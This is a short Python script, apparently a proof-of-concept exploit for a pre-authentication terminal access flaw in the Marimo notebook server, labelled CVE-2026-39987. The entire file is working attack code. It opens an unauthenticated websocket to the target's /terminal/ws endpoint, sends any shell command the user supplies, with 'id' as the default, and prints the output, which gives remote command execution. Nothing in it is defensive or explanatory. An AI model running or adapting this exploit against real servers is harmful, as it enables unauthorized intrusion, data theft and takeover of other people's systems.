import argparse
import sys
import time
import websocket

# Marimo pre-auth terminal access, CVE-2026-39987


def run(target, command):
    url = target.replace("http", "ws", 1).rstrip("/") + "/terminal/ws"
    ws = websocket.create_connection(url, timeout=10)
    time.sleep(1)
    ws.send(command + "\n")
    time.sleep(1)
    print(ws.recv())
    ws.close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Marimo terminal RCE")
    parser.add_argument("target")
    parser.add_argument("-c", "--command", default="id")
    args = parser.parse_args()
    run(args.target, args.command)
